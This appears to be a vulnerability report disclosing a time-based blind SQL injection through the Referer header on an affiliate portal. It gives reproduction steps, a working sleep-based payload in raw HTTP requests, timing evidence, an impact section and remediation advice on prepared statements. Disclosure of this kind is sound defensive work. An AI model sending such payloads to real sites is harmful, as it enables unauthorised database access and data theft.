## Title
Affiliate Portal - Time-Based Blind SQL Injection via `Referer` HTTP Header

## Description
**Affected URL:** https://affiliate.pwnedbox.site/

A Time-Based Blind SQL Injection vulnerability exists in the HTTP `Referer` request header handling on `affiliate.pwnedbox.site`. When a user visits the page or navigates from a referring URL, the backend extracts the `Referer` header value and interpolates it directly into a SQL query (`Query Results`) without parameterization or escaping. By appending a subquery-based timing payload (`1'XOR(select(1)from(select(sleep(10)))a)XOR'Z`) to the `Referer` header, an attacker forces the database server to pause execution for 10 seconds, delaying the HTTP response to `10,216` milliseconds (`cfOrigin;dur=10195` ms) and confirming arbitrary SQL execution.

## Steps to Reproduce
1. Navigate to `https://affiliate.pwnedbox.site/` and intercept the `GET / HTTP/2` request in Burp Suite Proxy.
2. Send the captured `GET / HTTP/2` request to Burp Repeater and modify the `Referer` header to include a time-based blind SQL injection payload: `Referer: https://affiliate.pwnedbox.site/1'XOR(select(1)from(select(sleep(10)))a)XOR'Z`.
3. Send the modified request and observe in the bottom-right status bar of Burp Repeater that the server response takes `10,216 millis` (`cfOrigin;dur=10195` ms) to return, confirming arbitrary SQL execution on the database backend.

## POC (Proof of Concept)
**Target Endpoint:** `https://affiliate.pwnedbox.site/`

**Original HTTP Request:**
```http
GET / HTTP/2
Host: affiliate.pwnedbox.site
Referer: [https://affiliate.pwnedbox.site/](https://affiliate.pwnedbox.site/)
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
```

**Time-Based Blind SQLi HTTP Request:**
```http
GET / HTTP/2
Host: affiliate.pwnedbox.site
Referer: [https://affiliate.pwnedbox.site/1'XOR(select(1)from(select(sleep(10)))a)XOR'Z](https://affiliate.pwnedbox.site/1'XOR(select(1)from(select(sleep(10)))a)XOR'Z)
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Connection: keep-alive
```

**Response Timing Confirmation:**
```http
HTTP/2 200 OK
Server-Timing: cfCacheStatus;desc="DYNAMIC"
Server-Timing: cfEdge;dur=15,cfOrigin;dur=10195
```
*(Total response time: `10,216` milliseconds)*

**Visual Evidence:**
- Affiliate portal (`affiliate.pwnedbox.site`) displaying **Your Referer Header** and **Query Results** while Burp Proxy captures `GET / HTTP/2` with `Referer: https://affiliate.pwnedbox.site/`.
  <img width="1703" height="1047" alt="image" src="https://github.com/user-attachments/assets/903e686e-7d5d-446e-ae71-fe713e04ce84" />

- Burp Suite Repeater sending `GET / HTTP/2` with `Referer: https://affiliate.pwnedbox.site/1'XOR(select(1)from(select(sleep(10)))a)XOR'Z` and recording a `10,216 millis` (`10.2s`) server delay.
  <img width="1913" height="881" alt="image" src="https://github.com/user-attachments/assets/ad66f83b-52f9-408f-83b8-f2818cec89cc" />

## Impact
Because untrusted HTTP header values (`Referer`) are concatenated directly into backend SQL queries:
- **Unauthorized Database Exfiltration:** Attackers can extract all data from the backend database—including affiliate user records, referral tracking tokens, credentials, and internal tables—using boolean-based or time-based blind SQL injection techniques.
- **Database & Server Compromise:** Depending on database user privileges, attackers can modify or delete affiliate records or leverage file-write primitives (`INTO OUTFILE`) against the web server.

## Remediation
1. **Use Prepared Statements (Parameterized Queries):** Refactor the database lookup handling `$_SERVER['HTTP_REFERER']` on `affiliate.pwnedbox.site` to use `mysqli_prepare()` or PDO prepared statements with bound parameters (`mysqli_stmt_bind_param($stmt, "s", $referer)`) rather than interpolating the `Referer` header directly into the SQL query string. 2. **Validate & Sanitize HTTP Header Inputs:** Treat all HTTP request headers (`Referer`, `User-Agent`, `X-Forwarded-For`) as untrusted user input, validating URL format with `filter_var($referer, FILTER_VALIDATE_URL)` before processing or logging them.
